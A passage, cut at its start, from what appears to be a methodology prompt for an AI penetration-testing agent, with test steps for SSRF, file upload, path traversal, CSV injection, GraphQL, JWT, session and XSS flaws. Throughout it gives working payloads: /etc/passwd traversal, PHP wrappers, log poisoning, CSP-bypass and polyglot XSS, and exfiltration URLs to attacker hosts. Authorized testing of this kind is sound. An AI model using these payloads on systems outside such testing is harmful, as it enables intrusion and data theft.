     relationships that an SSRF primitive can exploit — internal services
     behind network boundaries often lack their own authentication.
  3. **Application architecture** (from config notes and recon): does the
     application act as a proxy to backend services? Were internal
     endpoints discovered during reconnaissance? The SSRF primitive
     inherits the network trust of the application server.
  4. **Response behavior**: does the application return the fetched
     content to the user (full read SSRF — can exfiltrate internal
     data), or is the response consumed internally (blind — limited to
     triggering side effects)? Check error messages — verbose errors
     that include the response status or body fragment from an internal
     service are partial-read SSRF.
- **Severity depends on what the SSRF reaches**, not on the SSRF itself:
  - Critical: the primitive reaches cloud metadata or internal services
    with sensitive data, AND response content is returned to the attacker
    (or credentials are in the response)
  - High: the primitive reaches internal services but response is blind;
    or it reaches localhost services behind loopback trust boundaries.
    Protocol support (`file://`, `gopher://`) increases severity only if
    there is evidence of what it can actually reach — protocol support
    alone is a capability, not an impact
  - Medium: outbound request confirmed, deployment context suggests
    internal services are reachable, but no evidence of sensitive data
    exposure
  - Low: outbound request to attacker-controlled URL only, no evidence of
    internal access, blind with no useful side effects
  Document the reasoning in the finding — what environment the app runs
  in, what internal services are plausibly reachable, and whether response
  content is returned

For file upload endpoints:
- Test file type validation bypass: double extensions (`shell.php.jpg`),
  null bytes (`shell.php%00.jpg`), MIME mismatch (Content-Type:
  `image/jpeg` with PHP body), case variation (`.pHp`, `.PhAR`),
  alternative extensions (`.php5`, `.phtml`, `.shtml`, `.jsp`, `.jspx`),
  trailing dots/spaces (`shell.php.` on Windows)
- Test path traversal in filenames (`../../../etc/passwd`, `..%2f`)
- Upload files with executable content (HTML with JS, SVG with scripts,
  polyglot JPEG/PHP files) and verify whether they execute when accessed
- Test Content-Type override: upload with `image/png` Content-Type, then
  access the file — does the server serve it with the original Content-Type
  or derive it from the extension? If it uses the extension, upload
  `.html` with script content for stored XSS
- Test for race conditions in upload processing: if the server validates
  after saving, upload and access the file simultaneously before
  validation completes

For directory traversal and file include (WSTG-ATHZ-01):
- Identify parameters that reference files: `page`, `file`, `template`,
  `include`, `doc`, `path`, `folder`, `style`, `lang` in URL query, POST
  body, or cookies
- Test local file inclusion (LFI): inject `../../../etc/passwd`,
  `....//....//etc/passwd` (filter bypass), `..%252f..%252f` (double URL
  encoding), null byte (`%00`) truncation on older runtimes. Check whether
  the response contains the file contents or changes behavior
- Test remote file inclusion (RFI): inject a `tool_oob_url` tracking URL —
  if the server fetches it, RFI is confirmed. This overlaps with SSRF but
  the vector is different (file include parameter vs URL/webhook parameter)
- If the application runs PHP, test wrapper protocols:
  `php://filter/convert.base64-encode/resource=index.php` (read source
  without execution), `data://text/plain;base64,PHN...` (requires
  `allow_url_include`), `zip://../uploads/avatar.jpg%23shell` (execute
  PHP inside uploaded ZIP), `expect://whoami` (if expect module loaded),
  `phar://` (deserialization via PHAR metadata)
- Advanced LFI techniques: path truncation by exceeding 4096-byte filename
  limit to drop `.php` suffix, `....//....//` when `../` is stripped
  non-recursively, UTF-8 encoded traversal (`..%c0%af` on older systems),
  `/proc/self/environ` for environment variable disclosure (Linux),
  `/proc/self/fd/N` to read open file descriptors including log files
  (log poisoning: inject PHP into User-Agent, then include the access log)

For mass assignment (WSTG-INPV-20):
- Identify what parameters the UI sends on registration, profile update, and
  other create/update forms. Then add extra parameters the API might accept
  but the UI doesn't expose: `role`, `isAdmin`, `permissions`, `verified`,
  `balance`, `discount`. Check if the server silently applies them.
- If source code is available, search for model definitions to find all
  fields on the object and test the ones not exposed in the UI.

For CSV injection (WSTG-INPV-21):
- Identify CSV/spreadsheet export features: reports, user lists, audit
  logs, transaction exports, admin dashboards with "export" buttons
- Inject formula-triggering prefixes in fields that appear in exports:
  `=1+1`, `+1+1`, `-1+1`, `@SUM(1,1)`. For OOB confirmation, use
  `=HYPERLINK("http://<tool_oob_url>","Click")` and poll with
  `tool_oob_retrieve_results` to detect if the formula executes when opened
- Test separator injection: inject `,"+1+1` to break out of a quoted
  cell and start a new cell with a formula prefix
- Download the export, inspect the raw content — if any cell starts with
  `=`, `+`, `-`, `@`, the application is not sanitizing formula prefixes
- Severity depends on who opens the export (admin reviewing user data =
  higher impact) and whether the export is shared externally

For CSRF (WSTG-SESS-05):
- Identify all state-changing endpoints (forms, API calls that create, update,
  or delete data). Check if they require a CSRF token.
- If a CSRF token is present: test if it's validated (submit with missing
  token, empty token, another user's token, a static/guessable token).
  Test if the token is tied to the session or reusable across sessions.
- If no CSRF token: check if SameSite cookie attribute provides protection.
  Test if the endpoint accepts cross-origin requests via `tool_http_request`
  with an `Origin: https://evil.example.com` header.
- For JSON APIs: test if the endpoint enforces Content-Type — if it accepts
  `application/x-www-form-urlencoded` as well as `application/json`, it may
  be vulnerable to cross-origin form submission.

For CSS injection (WSTG-CLNT-05):
- On inputs reflected in HTML attributes or style contexts, inject CSS
  payloads to test for data exfiltration (`background:url(//attacker/?data=)`)
  or page content manipulation.

For web messaging (WSTG-CLNT-11):
- Check if the app uses `postMessage`. If so, examine whether the message
  handler validates the origin. Test by sending messages from a cross-origin
  context with malicious payloads — unvalidated handlers are an XSS vector.

For reverse tabnabbing (WSTG-CLNT-14):
- Check external links with `target="_blank"` — if they lack
  `rel="noopener noreferrer"`, the opened page can redirect the opener
  via `window.opener.location` to a phishing page.

For excessive data exposure (WSTG-APIT-03):
- Compare what the API returns vs. what the UI displays. If the API response
  includes fields the UI doesn't render (internal IDs, email addresses,
  tokens, permissions, PII), the API is over-exposing data. Test across
  different credential roles.

For business logic (WSTG-BUSL):
- Test workflow step-skipping: jump to later steps without completing earlier ones
- Test function abuse: repeat actions beyond intended limits (e.g., applying
  discounts multiple times, exceeding rate-limited operations)
- Test data integrity: modify read-only fields, tamper with hidden form values,
  change object ownership via parameter manipulation

For sensitive data exposure:
- Check for sensitive data in URL parameters (tokens, credentials, PII) —
  these leak via server logs, browser history, and Referer headers
- Verify sensitive responses include appropriate Cache-Control headers
  (no-store on auth tokens, PII, financial data)
- Check cookie attributes on session and sensitive cookies: Secure,
  HttpOnly, SameSite, appropriate path scope

For web cache deception (WSTG-CONF-13):
- Only test if the application uses a CDN or caching layer — check response
  headers for `X-Cache`, `CF-Cache-Status`, `Age`, `X-Served-By`, `Via`,
  or if the config notes mention CDN/cache
- On an authenticated page that shows user-specific data, append a
  static-looking path segment: `/account/settings/nonexistent.css`,
  `/account/settings/logo.png`, `/account/settings/.js`
- If the page still returns user-specific content (status 200, same body),
  the server is not enforcing strict path matching
- Check caching headers on the modified-path response: if `Cache-Control`
  allows caching or `X-Cache: HIT` appears, the CDN may cache the
  authenticated response and serve it to other users
- Request the same modified path from an unauthenticated session — if it
  returns the previously authenticated user's data, web cache deception
  is confirmed

For error handling:
- Test fail-open behavior: send malformed auth tokens, oversized inputs,
  unexpected content types — verify the application fails closed (denies
  access) rather than granting access on error
- Send concurrent/racing requests to state-changing endpoints to check
  for race conditions (e.g., double-spend, duplicate actions).
  Advanced race condition techniques (PortSwigger):
  - **Single-packet attack**: send multiple HTTP/1.1 requests in a single
    TCP packet (or HTTP/2 concurrent streams) to eliminate network jitter
    and maximize collision probability. Use `tool_http_request_sequence`
    with minimal interval to approximate this.
  - **Limit overrun**: apply a discount, coupon, or vote multiple times
    by sending concurrent requests — if the check-then-act is not atomic,
    the limit can be exceeded
  - **Multi-endpoint races**: race a password change against a login, or
    a session invalidation against a privileged action — state changes
    across different endpoints may not be synchronized
  - **Time-of-check-to-time-of-use (TOCTOU)**: race between validation
    (e.g., file type check) and consumption (e.g., file processing) —
    upload a benign file, then race to replace it before processing

For GraphQL endpoints (if discovered):
- Test introspection: send the following query via `tool_http_request`
  (POST to the GraphQL endpoint with `{"query": "..."}` JSON body).
  If it returns the full schema, introspection is enabled in production.
  ```graphql
  query IntrospectionQuery {
    __schema {
      queryType { name }
      mutationType { name }
      subscriptionType { name }
      types { ...FullType }
      directives { name description locations args { ...InputValue } }
    }
  }
  fragment FullType on __Type {
    kind name description
    fields(includeDeprecated: true) {
      name description args { ...InputValue }
      type { ...TypeRef } isDeprecated deprecationReason
    }
    inputFields { ...InputValue }
    interfaces { ...TypeRef }
    enumValues(includeDeprecated: true) { name description isDeprecated deprecationReason }
    possibleTypes { ...TypeRef }
  }
  fragment InputValue on __InputValue {
    name description type { ...TypeRef } defaultValue
  }
  fragment TypeRef on __Type {
    kind name ofType { kind name ofType { kind name ofType { kind name
    ofType { kind name ofType { kind name ofType { kind name
    ofType { kind name } } } } } } }
  }
  ```
- Test query depth and complexity limits: GraphQL schemas often have
  circular references between types (e.g., Post → Author → Posts →
  Author → ...). Send deeply nested queries that exploit these cycles
  to check for depth/complexity limits:
  ```graphql
  query {
    posts {
      title
      author {
        posts {
          title
          author {
            posts {
              title
            }
          }
        }
      }
    }
  }
  ```
  If the server resolves this without error or timeout, it lacks depth
  limits — an attacker can craft queries with hundreds of nesting levels
  to cause resource exhaustion (DoS)
- Test batching attacks: GraphQL supports executing multiple queries in a
  single HTTP request by sending a JSON array. This can bypass rate limiting
  on sensitive operations (e.g., login). Send a batch request to check if
  batching is enabled:
  ```http
  POST /graphql HTTP/1.1
  Content-Type: application/json

  [
      {"query":"{user(username: \"admin\") {uuid}}"},
      {"query":"{post(id: 1) {title}}"}
  ]
  ```
  If the endpoint returns an array of results, batching is enabled. Then
  test whether rate limits apply per-HTTP-request or per-query — if an
  attacker can pack 1000 login queries into one request, a 5 req/s rate
  limit becomes 5000 attempts/s
- Test field suggestion and error-based enumeration of types/fields
- Test injection through GraphQL arguments: identify queries that accept
  parameters (if you omit a required argument, the error reveals the
  expected type and name). Inject SQL payloads into string arguments
  (e.g., `' OR 1=1-- -`). If the backend passes arguments directly to
  SQL, the response will leak data or throw verbose SQL errors. For
  UNION-based exploitation: match the column count to the number of
  fields in the returned GraphQL type (use introspection to count), and
  use `GROUP_CONCAT()` to bypass single-row return limits
- Test XSS through GraphQL: inject XSS payloads into query arguments
  and check if the frontend renders returned data unsafely. Also test
  error-based reflection — supply an invalid type (e.g., a string XSS
  payload where an integer ID is expected) and check if the error
  message reflects the input unencoded. Important: reflection in the
  raw JSON response does not guarantee browser execution — verify with
  `tool_browser_navigate` and `tool_browser_execute_js` that the
  payload actually executes in the frontend context
- Test IDOR via GraphQL: use type introspection to discover all fields
  on user/object types (including sensitive fields like `password`,
  `email`, `token`):
  ```graphql
  { __type(name: "UserObject") { name fields { name type { name kind } } } }
  ```
  Then query other users' data by manipulating arguments (username, ID)
  and requesting the sensitive fields. Check whether the API enforces
  per-field authorization or returns everything the type exposes
- Test mutations for privilege escalation: enumerate all mutations and
  their input types via introspection:
  ```graphql
  query {
    __schema { mutationType { name fields { name args { name defaultValue
    type { ...TypeRef } } } } }
  }
  fragment TypeRef on __Type { kind name ofType { kind name ofType {
    kind name ofType { kind name } } } }
  ```
  Then query each input type's fields with `__type(name: "InputName")
  { inputFields { name description defaultValue } }`. Look for
  role/privilege fields in registration or update mutations — try
  setting `role: "admin"` or similar values to escalate privileges.
  Also check if mutations enforce authorization (can a low-privilege
  user call admin-only mutations?)

For blind vulnerabilities (SSRF, blind XSS, XXE):
- Use `tool_oob_url` with a descriptive label to generate tracking URLs
  (auto-connects to the pre-deployed interactsh server on first call)
- Inject the URL as a payload via `tool_http_request` or `tool_browser_fill`
- Use `tool_oob_retrieve_results` to detect callbacks — check after a short delay (5-10 seconds)
- Call `tool_oob_disconnect` when blind testing is complete
- If `tool_oob_url` returns an error about missing env vars, log the limitation and skip blind testing

**Evidence**: Take screenshots at each proof-of-concept step. When updating a
finding's description via `update_finding`, embed screenshot paths as markdown
images directly in the description text: `![caption](evidence/screenshots/filename.png)`.
This ensures reviewers see the visual proof inline in the finding without
chasing separate evidence files. Also save the HTTP request/response via
`update_finding` with `evidence_type="log"` or `evidence_type="response"`.

### 3. Cross-User and Privilege Testing — sequential

Test authorization boundaries using available credential roles. Sequential because
cross-user tests affect shared application state.

**Credential check:** If only one credential is configured, log a warning to the
journal: cross-user and privilege escalation testing requires at least two
credentials with different privilege levels (e.g., admin + regular user). With a
single credential, test unauthenticated vs. authenticated access only. Do NOT
skip this phase — unauthenticated access testing is still valuable.

**Auth mechanism check:** Read insights.md for the authentication mechanism
identified in Phase 1 — what credential is used, how the browser sends it,
and where it is stored. Match your testing approach to the actual mechanism:
- **Browser-managed credentials** (session cookie, HTTP Basic/Digest, JWT
  stored in httpOnly cookie): the browser attaches them automatically, so
  CSRF (WSTG-SESS-05), session fixation (WSTG-SESS-03), cookie attribute
  checks, and SameSite bypass are all relevant. Swap cookies between users
  for access control tests.
- **Application-managed credentials** (token in Authorization header, custom
  header, localStorage/sessionStorage): the browser does NOT send them
  automatically, so CSRF is not applicable (WSTG-SESS-05). Session fixation
  as defined by WSTG-SESS-03 (cookie preserved across login) does not apply
  either — but check that the application issues a new token after login and
  does not reuse a pre-authentication token. Test token replay, signature
  bypass, expiration enforcement. Swap Authorization headers between users
  for access control tests.
- **Hybrid** (OAuth token stored in cookie, JWT in cookie + API key in
  header): both browser-managed and application-managed attacks may apply —
  test both vectors.
- **WebSocket**: determine whether the WS upgrade authenticates via cookie
  (browser-managed), a token in the Sec-WebSocket-Protocol header, or a
  message-level handshake after connect. Cross-Site WebSocket Hijacking
  (CSWSH, WSTG-CLNT-10) is a CSRF-like attack that only works when the
  browser auto-sends cookies with the upgrade request — do not test CSWSH
  if the endpoint uses token-based auth independent of cookies.
If the mechanism was not identified in Phase 1, determine it now before
proceeding — do not guess.

Authorization bypass (WSTG-ATHZ-02):
- **Unauthenticated access**: request every sensitive endpoint without credentials
  via `tool_http_request` (forced browsing). Check if the app returns data or
  redirects to login.
- **Horizontal bypass**: use two credentials at the same privilege level. For each
  request, swap session identifiers and user-specific parameters between them.
  Compare response content — if user A sees user B's data, horizontal authz is
  broken.
- **Vertical bypass**: use a lower-privileged credential to request admin-only
  endpoints and operations. Check if the request succeeds and produces the
  expected privileged effect (e.g., user creation, config changes).
- **Header bypass**: test if the app honors `X-Original-URL` or `X-Rewrite-URL`
  headers that override the request path — send a request to `/` with
  `X-Original-URL: /admin` to bypass front-end access controls. Also test
  IP-spoofing headers (`X-Forwarded-For`, `X-Client-IP`, `X-Remote-Addr`) with
  loopback values (`127.0.0.1`, `::1`) on admin endpoints restricted by IP.

IDOR (WSTG-ATHZ-04):
- Use at least two accounts with different data. Swap object identifiers between
  them to eliminate guessing — you know exactly which objects belong to which user.
- When testing for IDOR, ensure the resources targeted by the test exist. If
  they don't exist, create them with the appropriate user identities before
  testing. Do not mark IDOR as false_positive on an empty environment — that
  proves nothing.
- Test four IDOR patterns:
  1. **Parameter → database record**: change ID parameters (user ID, invoice ID,
     order ID) to access another user's data
  2. **Parameter → system operation**: change user/target parameters on
     state-changing actions (password change, account update) to affect another
     user's account
  3. **Parameter → file access**: change file references to retrieve files
     belonging to other users (also test path traversal: `../../../etc/passwd`)
  4. **Parameter → application functionality**: change menu/feature identifiers
     to access functionality not assigned to the current role
- Check for compound references — the object identifier may be split across
  multiple parameters. Modify all relevant parts together.
- Examine response content, not just status codes. A 200 that returns your own
  data is not IDOR. A 200 that returns another user's data is.

Auth flow bypass (WSTG-ATHN-04):
- Using the auth flow mapped in reconnaissance, attempt step-skipping (jump
  directly to final redirect URL), authorization code replay, redirect_uri
  tampering (replace with attacker-controlled domain), and state/nonce parameter
  removal — all via `tool_http_request`

Lockout mechanism (WSTG-ATHN-03):
- Send multiple failed login attempts (10-20) with wrong passwords for a
  valid account. Check if the account locks out and after how many attempts.
- If it locks: test if the lockout is time-based or permanent. Check if
  lockout can be used for DoS against legitimate users. Test if the lockout
  applies per-IP, per-account, or both.
- If it doesn't lock: the endpoint is vulnerable to brute force — cross-
  reference with `tool_test_rate_limit` results.

Password change and reset (WSTG-ATHN-09):
- Test password reset flow: request a reset, examine the reset token for
  entropy and expiration. Test if the token works after a second reset is
  requested (old tokens should be invalidated). Test if the reset link
  leaks the token in the Referer header.
- Test password change: verify it requires the current password. Check if
  changing the password invalidates all other active sessions.
- Test user enumeration via reset: compare responses for existing vs
  non-existing accounts — timing and content differences reveal valid users.

OAuth-specific (WSTG-ATHZ-05):
- If the app uses OAuth: test for open redirect in the authorization
  endpoint (manipulate redirect_uri to an attacker domain or subdirectory).
  Test PKCE downgrade — send authorization request without code_challenge
  and check if the server still issues a code. Test scope escalation —
  request broader scopes than the client is authorized for. Check if
  authorization codes are single-use (replay after exchange). Check for
  client credential leakage in JS bundles or page source.

Session management (WSTG-SESS-01):
- **Collect multiple tokens**: log in several times and collect session tokens.
  Also collect pre-authentication and post-authentication tokens separately.
- **Structural analysis**: check if tokens contain embedded cleartext data (IPs,
  usernames, timestamps). Try Base64-decoding and hex-decoding the token. Look
  for delimiters that reveal internal structure.
- **Randomness**: compare variable portions across samples. Check for sequential
  patterns, time-based components, or short character sets that reduce entropy.
- **Cookie attributes**: verify Secure, HttpOnly, SameSite flags on session
  cookies. Check expiration settings — persistent cookies with long lifetimes
  on sensitive sessions are a finding. Check Cache-Control headers.
- **Fixation**: compare the session token before and after login. If it doesn't
  change, the app is vulnerable to session fixation.
- **Brute force feasibility**: assess token entropy (character set × length),
  session duration, and whether rate limiting exists on session endpoints.
  Short tokens + long sessions + no rate limiting = feasible brute force.
- Test logout (WSTG-SESS-06): verify session tokens are invalidated
  server-side after logout by replaying the old token via `tool_http_request`
- Test session timeout (WSTG-SESS-07): verify sessions expire after a
  reasonable inactivity period — replay an old token after waiting
- Concurrent sessions (WSTG-SESS-11): log in from two sessions
  simultaneously. Check if the app limits concurrent sessions per user.
  For sensitive apps (banking, admin panels), unlimited concurrent sessions
  from different IPs is a finding.

Session puzzling (WSTG-SESS-08):
- Identify pages that set session state based on user input without full
  authentication: password reset (sets user identifier), account recovery,
  registration confirmation, support ticket flows
- Access these pages to populate session state, then navigate to privileged
  pages that consume that session state (admin dashboard, account settings,
  user profile) without authenticating
- If a privileged page grants access or shows data based on session state
  set by the unauthenticated flow, session variable overloading is confirmed
- Compare session contents (decode cookie or inspect via `tool_browser_execute_js`)
  before and after visiting each flow — look for shared variable names
  reused across different application contexts

JWT testing (WSTG-SESS-10):
- If the app uses JWTs (check Authorization: Bearer headers, cookie values
  that decode as base64 JSON with header.payload.signature structure):
- Use `tool_jwt_decode` to inspect the token's header (algorithm), payload
  (claims, expiration, sensitive data), and signature status.
- **Algorithm none**: use `tool_jwt_decode` to get the payload, then
  `tool_jwt_encode` with algorithm="none" and the same payload. Send the
  unsigned token via `tool_http_request`. If the server accepts it,
  signature verification is broken.
- **Algorithm confusion**: if the header shows RS256 (asymmetric), use
  `tool_jwt_encode` with algorithm="HS256" and key=<public_key_pem> to
  sign with the public key as the HMAC secret. If the server accepts it,
  the key validation is flawed.
- **Signature verification**: use `tool_jwt_decode` to get the payload,
  modify a claim (e.g., change `user_id` or `role`), then
  `tool_jwt_encode` with the original algorithm but no valid key. If the
  server accepts the modified token, signatures aren't verified.
- **Expiration enforcement**: use `tool_jwt_encode` to create a token with
  an `exp` claim in the past. If the server accepts it, expiration isn't
  enforced.
- **Sensitive data in payload**: use `tool_jwt_decode` and check the
  payload for passwords, internal IDs, PII — JWT payloads are not
  encrypted, only signed.
- Use `tool_test_rate_limit` on login and sensitive endpoints to check
  brute-force protection
- Use `tool_http_request` with different `creds_role` values for each
  available credential

For WebSocket endpoints:
- Use `tool_ws_connect` with valid credentials, invalid credentials, and no
  credentials to test whether auth is enforced on upgrade. Examine which
  connections succeed and what response headers differ.
- Use `tool_ws_send` to test per-message auth: send messages on connections
  established with different credential levels and compare responses
- Use `tool_ws_fuzz` with injection payloads on WS message fields

For browser-dependent auth flows:
- Authenticate the browser at the start of any test that requires an
  authenticated session. Read insights.md for login details recorded during
  Phase 1 reconnaissance, then:
  1. `tool_browser_navigate` to the app URL (follows OAuth/SSO redirects
     naturally — Playwright handles redirects to auth providers internally)
  2. `tool_browser_get_page_source` to inspect the login form HTML
  3. Identify username/password fields and submit button from the HTML
  4. `tool_browser_fill` and `tool_browser_click` to complete the login
  5. Verify: check cookies with `tool_browser_get_cookies` and confirm
     the browser is on the target domain
  Auth provider domains listed in config.md's `## Auth Domains` section
  are reachable via browser redirects — the browser follows the OAuth/SSO
  redirect from the in-scope app URL to the auth provider and back.
  Record the successful login process in insights.md so other testers
  can replicate it without re-discovering the form.
- After login, verify authentication: check that cookies are set and the
  URL is on the target domain.
- The browser session persists across tool calls — no need to re-login for
  each test. Call `tool_browser_close` only when you need a fresh
  unauthenticated session.
- Use `tool_browser_set_cookies` to switch between credential sessions
  when testing cross-user scenarios.
- Use `tool_browser_screenshot` to capture authenticated page states as
  evidence.

### Quality bar for confirmed findings

The tester's ReAct loop must meet these criteria before confirming:
- Evidence includes dynamic proof (HTTP response, screenshot, OOB callback) —
  source-code-only reasoning is not sufficient for "confirmed"
- Evidence actually demonstrates the vulnerability, not a generic error or
  unrelated behavior
- The behavior is a genuine vulnerability, not intended functionality (e.g.,
  "admin can delete resources" is by-design, not a finding)

**Client-side findings require browser execution proof.** XSS (reflected,
stored, DOM), CSRF, clickjacking, open redirect, client-side template
injection, prototype pollution, and any other vulnerability whose impact
depends on browser execution MUST be reproduced in the browser to be
confirmed. None of the following count as confirmation without browser
execution proof:
- A payload reflected or stored in an HTTP response body
- A malicious URL (javascript:, data:) stored in a database field or API response
- Source code analysis showing an unsafe sink (innerHTML, href, eval)
- An API accepting and storing a crafted value

All of these are leads, not proof. The tester MUST open the browser,
trigger the payload (navigate to the page, click the link, submit the
form), and verify execution via `tool_browser_execute_js`. Without this
step, classify as `not_confirmed` with a note explaining what was found
and what remains to be verified in the browser.

**Browser failure is a blocking issue.** If `tool_browser_navigate` or any
browser tool fails (permission error, crash, timeout on launch), STOP
client-side testing immediately. Do NOT silently fall back to HTTP-only
testing and confirm client-side findings without browser proof. Instead:
1. Log the error in the journal with the exact error message
2. Classify all client-side findings as `not_confirmed` with a note:
   "Browser tools unavailable — cannot verify client-side execution"
3. Report the infrastructure issue so it can be fixed before re-running

Falling back to API-only testing for XSS, CSRF, clickjacking, or any
browser-dependent finding produces unreliable results and violates the
evidence standard above.

If the browser is not authenticated, complete the browser login flow first
(see "browser-dependent auth flows" above). Client-side findings tested in
an unauthenticated browser context may miss vulnerabilities that only appear
on authenticated pages (stored XSS in user-generated content, CSRF on
state-changing forms, browser storage of session data).

**XSS verification principle (WSTG-INPV-01, INPV-02, CLNT-01):**

The tester must prove code execution in the browser, not just payload
reflection in an HTTP response. The authoritative confirmation is
`tool_browser_execute_js` observing a side effect the payload caused.
Screenshots are supporting evidence, not proof on their own.

**How to verify execution.** Design each payload to produce a
programmatically observable side effect, then confirm it fired:
- `window.__xss_fired = true` → check with `tool_browser_execute_js`
- `document.title = 'XSS_CONFIRMED'` → read back with `tool_browser_execute_js`
- `document.cookie = 'xss_test=1'` → check with `tool_browser_get_cookies`
- Create a DOM element with a known ID → query it with `tool_browser_execute_js`

Choose whichever method fits the injection context. If CSP blocks
inline scripts, cookie-based or DOM-based markers may still work. If
the injection point is inside a JS string literal, a DOM mutation is
more natural than a cookie. Adapt the verification to the target.

**Pivoting when payloads are blocked.** If `<script>` tags are
filtered or CSP prevents inline execution, the tester should pivot —
not give up. The WSTG XSS filter evasion guidance applies:
- Try event handlers (`onerror`, `onfocus`, `onload`) on elements
  like `<img>`, `<svg>`, `<details>`, `<input>`
- Try encoding variants (`%3c`, case mixing, recursive nesting)
- Try attribute-breakout injection (`">...`)
- Try DOM XSS via client-side sources (location.hash, postMessage,
  window.name) that bypass server-side filters entirely
- If source code is available, read the sanitization logic and craft
  payloads that specifically bypass it

Advanced XSS techniques — use when basic payloads are filtered or CSP
is restrictive:
- **Mutation XSS (mXSS)**: payloads that are safe as strings but become
  dangerous after the browser's HTML parser normalizes them —
  `<math><mtext><table><mglyph><style><!--</style><img src=x onerror=
  alert(1)>` exploits parser re-serialization differences
- **Polyglot payloads**: single payload valid in multiple injection
  contexts — `jaVasCript:/*-/*\`/*\\`/*'/*"/**/(/* */oNcliCk=alert()
  )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\x3csVg/
  <sVg/oNloAd=alert()//>\x3e`
- **CSP bypass via JSONP**: if CSP allows a domain that hosts JSONP
  endpoints (Google APIs, CDNs), inject `<script src="https://allowed.
  domain/jsonp?callback=alert"></script>`
- **CSP bypass via base tag**: `<base href="https://attacker.com/">`
  redirects relative script imports to attacker-controlled domain
- **CSP bypass via dangling markup**: `<img src="https://attacker.com/
  collect?` to exfiltrate subsequent HTML as part of the URL
- **DOM clobbering**: `<form id="x"><input name="action" value="
  javascript:alert(1)">` to override JS variable lookups via named
  DOM element access
- **Prototype pollution to XSS**: `?__proto__[innerHTML]=<img/src/
  onerror=alert(1)>` or via JSON merge — pollute Object.prototype to
  inject sink values
- **SVG/XML namespace tricks**: `<svg><animate onbegin=alert(1)>`,
  `<svg><set attributename=onmouseover to=alert(1)>`
- **No-interaction event handlers** (PortSwigger): `onanimationstart`
  with CSS keyframes, `oncontentvisibilityautostatechange` (fires on
  `<input type=hidden>`), `<details ontoggle open>`, `<audio
  onloadstart><source>` — these auto-fire without user interaction
- **Custom/unknown tags**: `<xss autofocus onfocus=alert(1) tabindex=1>`
  bypasses tag allowlists that only block known HTML elements
- **Shadow DOM**: `<template shadowrootmode=open><slot onslotchange=
  alert(1)>` — payloads inside shadow DOM may bypass sanitizers that
  only inspect the light DOM
- **Non-recursive filter bypass**: `<scr<script>ipt>alert(1)</scr
  </script>ipt>` — when the filter strips `<script>` once but doesn't
  recurse, the outer fragments reassemble
- **Slash as attribute separator**: `<audio src/onerror=alert(1)>`
  bypasses filters expecting space-separated attributes
- **AngularJS sandbox escape** (if Angular detected): `{{constructor.
  constructor('alert(1)')()}}` for Angular < 1.6
- **Blind stored XSS**: inject payloads that fire when an admin or
  different user views the data (e.g., in admin panels, support tickets,
  log viewers) — use OOB callbacks (`<img src=OOB_URL>`) to detect
  execution in contexts you can't directly observe

The tester decides the approach based on what it observes. If the
first payload is filtered, analyze how (stripped, encoded, blocked by
WAF) and adapt. Log each pivot in the journal so the reasoning is
traceable.

**Stored XSS** (WSTG-INPV-02) requires two phases: store the payload
(via `tool_browser_fill` + submit or API), then navigate to the
display page and verify execution there. The payload must fire on view,
not on submit.

**DOM XSS** (WSTG-CLNT-01) does not involve server reflection at all.
Identify sources (location.hash, location.search, document.referrer,
postMessage, window.name) and sinks (innerHTML, document.write, eval,
location assignment) from JS bundle analysis or source code. Craft
payloads through the source and verify the sink executes them.

**CSRF verification (WSTG-SESS-05):** Missing anti-CSRF tokens or
headers alone is not enough — demonstrate a cross-origin state change.
The proof requires showing that a request from a different origin,
carrying only browser-managed credentials (cookies, HTTP auth),
succeeds in performing a state-changing action. Verify by checking
the state actually changed (resource created/modified/deleted), not
just that the request returned 200. If the app uses SameSite cookies,
JSON Content-Type enforcement, or custom header requirements (e.g.,
X-CSRFToken), the tester should try bypassing each: SameSite=Lax
allows top-level GET navigations; JSON endpoints may accept
`text/plain` enctype; custom headers may not be checked on all
methods. Adapt the attack to the defenses actually present.

**Open redirect verification (WSTG-CLNT-04):** The browser must
actually navigate to the external URL — verify via
`tool_browser_execute_js("window.location.href")`. If server-side
redirect parameters are validated (allowlist, same-domain check),
pivot to client-side redirect vectors: `javascript:` URIs in
location assignment, DOM-based redirects via location.hash/search
(identify from source or JS bundles), protocol-relative URLs
(`//evil.com`), or parameter pollution to break URL parsers.
A 302 that rewrites the target to the same domain is not a
vulnerability — the redirect must land on an attacker-controlled
domain.
- If the browser returns a blank page, fails to render, or the screenshot
  is grey/empty, the test is inconclusive — classify as `not_confirmed`,
  not `confirmed`.
- If source code analysis suggests a vulnerability but browser execution
  cannot reproduce it, classify as `not_confirmed` with a note explaining
  what was attempted and why it did not execute.

**Screenshot quality.** Before capturing an evidence screenshot:
1. Ensure the page is in the relevant state — authenticated if testing
   authenticated features, on the correct page, showing the result of
   the test action (not a login page or redirect intermediate).
2. Dismiss overlays, modals, welcome banners, cookie consent dialogs,
   and tour prompts that obscure the page content. Use
   `tool_browser_click` on close/dismiss buttons or
   `tool_browser_execute_js` to remove overlay elements
   (e.g., `document.querySelector('.modal-backdrop')?.remove()`).
3. Only capture screenshots that demonstrate something — the
   vulnerability, the application state, or the test result. Login
   pages, loading spinners, and redirect intermediates are not evidence.
   Use `tool_browser_screenshot` deliberately when the page shows what
   you need to prove.

**Screenshot evidence linking.** `tool_browser_screenshot` returns a
`screenshot.path` field. When a screenshot supports a finding's
conclusion, the tester MUST call `update_finding` with that path as
evidence content and `evidence_type="screenshot"`. Embed it in the
finding description with a caption that tells the reader what they
are looking at and why it matters:
`![Dashboard showing XSS payload executed — document.title changed to 'XSS_CONFIRMED'](evidence/screenshots/filename.png)`.
The caption should describe what is visible in the screenshot and how
it proves or disproves the finding — a reader who cannot open the
image should still understand the evidence from the caption alone.
Do not use generic captions like "screenshot" or "browser output".
A screenshot that exists on disk but is not linked to a finding is
orphaned and useless as evidence.

**Any finding where the browser was used requires screenshot evidence.**
If a tester used `tool_browser_navigate`, `tool_browser_fill`,
`tool_browser_click`, or any browser tool during testing, the finding
MUST include at least one screenshot captured via `tool_browser_screenshot`
showing the result — the vulnerability in action, the response state, or
the behavior being tested. A finding tested via browser with no screenshots
is not backed by evidence and cannot be confirmed.

Screenshots of login pages, loading states, or unrelated pages do not
qualify as evidence. Each screenshot must show the specific test result
and be linked to the finding via `update_finding`.

Findings that lack dynamic proof should be classified as `not_confirmed`.
Findings that describe intended behavior should be classified as `false_positive`
with `classification: by_design`.

## Coverage Criteria

Reconnaissance (WSTG-INFO, WSTG-CONF):
- Application fingerprinted: frameworks, server software, technology stack identified (INFO-02)
- Endpoint discovery via crawl + JS bundle analysis + API schema (provided or discovered) + source routes (when source available)
